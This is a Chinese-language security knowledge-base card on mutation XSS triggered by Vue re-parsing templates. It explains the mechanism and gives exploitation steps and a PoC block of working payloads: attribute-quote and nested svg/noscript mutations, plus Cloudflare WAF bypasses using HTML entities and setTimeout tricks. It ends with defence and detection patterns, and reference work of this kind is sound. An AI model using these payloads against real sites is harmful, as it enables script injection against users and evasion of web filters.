---
id: web-generic-xss-vue-attribute-quote-svg-noscript-mxss
title: Vue 解析模板引发 mXSS：属性名混入引号 / 多层 svg-noscript 在 Vue 重解析后突变，把被 HTML 过滤器放行的反射输入变成可执行 DOM
type: scenario
domain: web
path: web/generic/xss
technique: vue-template-reparse-attribute-quote-svg-noscript-mutation-xss
tags:
- vue
- xss
- mxss
- mutation
- html-filter
- waf-bypass
- cloudflare
- javascript
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V977
  verified_at: '2026-11-20T22:16:43+08:00'
  notes: 已对照原文核对；title 属性引号突变输入/输出、&lt;/&Tab; 实体+setTimeout(top.name)、setTimeout(/alert(1)/.source) 简化绕过、<xyz<img/src onerror>>、多层 svg/noscript 突变与 WAF 变体、v3 同样有效均与原文一致；template/xmp/noscript 部分示例原文需手动 DOM 序列化，卡片已注明；原文未声明 Vue 受影响版本区间故未设 affected_versions；在线 POC 为外链未验证。
url: /docs/web/generic/xss/web-generic-xss-vue-attribute-quote-svg-noscript-mxss/
draft: false
kb_aliases:
- Vue mXSS
- Vue 突变 XSS
- 属性引号突变
- svg svg noscript iframe 突变
- Cloudflare WAF HTML 实体绕过
- setTimeout(/alert(1)/.source)
- framework induced mXSS
---

## 一句话结论

Vue 编译模板时会解析并重建 DOM，且对属性名中的引号处理不当：输入 `<x title"="<iframe	onload	=alert(1)>">` 被 Vue 处理后，原本位于属性值里的 `<iframe onload=...>` 会逃逸成真实标签执行；多层 `<svg><svg><b><noscript></noscript><iframe onload=...></noscript></b></svg>` 也会在 Vue 重建后让 noscript 内的 iframe 被渲染。由于这种突变发生在浏览器端过滤器之后，只做过一次 HTML 过滤的反射输入也能变成 mXSS；配合 HTML 实体编码与 `setTimeout(/alert(1)/.source)` 还可绕过 Cloudflare 一类 WAF。

## 原理

- 传统 mXSS 依赖 DOM 被再次序列化/解析（如 innerHTML 读写），纯反射输入通常不会突变。Vue 的模板编译流程恰好会对输入模板做词法分析、解析属性、删除非法属性名并重新构建 DOM，因此满足「注入后再修改」的条件。
- 属性引号混乱：Vue 解析属性名时遇到引号会解码属性值并丢弃无效的属性名，导致原本应是属性值文本的 `<iframe onload=alert(1)>` 被当作独立标签渲染（原文输出 `"="<iframe onload="alert(1)">"></iframe>`）。
- 标签嵌套突变：多个 SVG 标签与 `<noscript>`/`<b>` 的组合在 Vue 重建 DOM 时改变解析状态，noscript 的 rawtext 上下文失效，内部的 iframe 被浏览器渲染并触发 onload。`<template>` 标签会被 Vue 删除但保留内部标签，`<xmp>`/`<noscript>` 也可作为突变原语（部分示例需要额外一次 DOM 序列化）。
- 为什么能绕过过滤器：HTML 过滤器（WAF 的 HTML 检测、白名单 sanitizer）看到的是「合法属性 + 转义文本」，而 Vue 在浏览器端把它重新解析成危险 DOM；防御方检查的字符串与最终执行的 DOM 不一致。
- WAF 绕过细节：用 HTML 实体（`&lt;`、`&gt;`、`&Tab;`）让 Cloudflare 放行 onload 等关键字，解码后仍是合法标签；用 `setTimeout(/alert(1)/.source)` 执行正则对象的 source 字符串，避免直接出现 `alert(1)` 文本。

## 触发条件

- 用户输入进入 Vue 模板且会被 Vue 编译/重建（模板注入或把输入作为模板渲染），不是纯文本插值。
- 输入先经过只在字符串层面生效的 HTML 过滤器/WAF 并被放行；浏览器端由 Vue 再次解析时发生突变。
- Vue 2 与 Vue 3 均受影响（原文称文章中大部分向量在 v3 可用）；具体突变结果依赖浏览器 HTML 解析器。

## 利用步骤

1. 属性引号突变：注入 `<x title"="<iframe	onload	=alert(1)>">`，观察 Vue 渲染后的 DOM 出现真实 iframe 与 onload。
2. 若 WAF 拦截 `onload=` 或 `alert(1)`，使用实体混淆：`<x title"="&lt;iframe&Tab;onload&Tab;=setTimeout(top.name)&gt;">`（利用 window.name 承载代码），或简化版 `<x title"="<iframe	onload	=setTimeout(/alert(1)/.source)>">`。
3. 无手动 DOM 操作的嵌套突变：`<xyz<img/src onerror=alert(1)>>` 渲染为 `<img src="" onerror="alert(1)">>`。
4. 多层 SVG/noscript 突变：`<svg><svg><b><noscript></noscript><iframe	onload=alert(1)></noscript></b></svg>`，渲染结果中 iframe 脱离 noscript 生效；WAF 变体把 onload 值替换为 `setTimeout(/alert(1)/.source)`。
5. 其它可组合原语：`<x < x="<iframe onload=alert(0)>">`、`<x = x="<iframe onload=alert(0)>">`、`<x ' x="<iframe onload=alert(0)>">`；`<template>`/`<xmp>`/`<noscript>` 删除标签后保留内部内容的行为可用于构造二次突变。

## PoC

```html
<!-- 属性引号突变 -->
<x title"="<iframe	onload	=alert(1)>">

<!-- Cloudflare WAF：实体编码 + window.name -->
<x title"="&lt;iframe&Tab;onload&Tab;=setTimeout(top.name)&gt;">

<!-- 简化 WAF 绕过 -->
<x title"="<iframe	onload	=setTimeout(/alert(1)/.source)>">

<!-- 多层 svg/noscript 反射突变（无需手动 DOM 操作） -->
<svg><svg><b><noscript></noscript><iframe	onload=alert(1)></noscript></b></svg>

<!-- WAF 变体 -->
<svg><svg><b><noscript></noscript><iframe	onload=setTimeout(/alert(1)/.source)></noscript></b></svg>
```

说明：原文以 jsfiddle/POC 页面验证突变输出（如 `<p><svg><svg></svg></svg><b><noscript></noscript><iframe onload="alert(1)"></iframe></b></p>`）；实际渲染受浏览器解析器影响，需在目标浏览器确认。

## 变体与关联

- CSP 场景：若页面启用 CSP 且开启 unsafe-eval，可把突变载荷中的原生 onload 换成 Vue `@error` 表达式，由 Vue 事件系统执行，见 [[web-generic-xss-vue-mxss-csp-event-handler-bypass]]。
- 其它框架/sanitizer 引发的 mXSS 见 [[web-generic-xss-dompurify-mxss-caption-flattening]]、[[web-generic-xss-marked-sanitize-html-node-html-parser-mxss]]、[[web-generic-xss-justhtml-rawtext-style-serialization-mxss]]；本卡的特殊性是突变由 Vue 模板引擎本身触发。
- 突变后可用模板表达式 gadget 进一步执行代码，见 [[web-generic-xss-vue-template-expression-scope-function-constructor]]。

## 检测与防御

- 在 Vue 渲染前对用户输入做上下文感知的 HTML 编码，禁止把不可信输入作为模板编译；生产使用 runtime-only 构建可消除模板重解析面。
- 不要依赖单次字符串层面的 HTML 过滤器；sanitizer 应在最终 DOM 上下文验证，或对输出再次编码。WAF 规则需覆盖实体编码（`&Tab;`、`&lt;`、`&gt;`）与 `setTimeout(/.../.source)` 形式。
- 检测：请求中出现 `title"="`、`<svg><svg>`、`<noscript></noscript><iframe`、`&Tab;onload`、`setTimeout(/` 等突变特征；客户端监控 DOM 中由模板引擎新插入的 iframe/事件处理器。
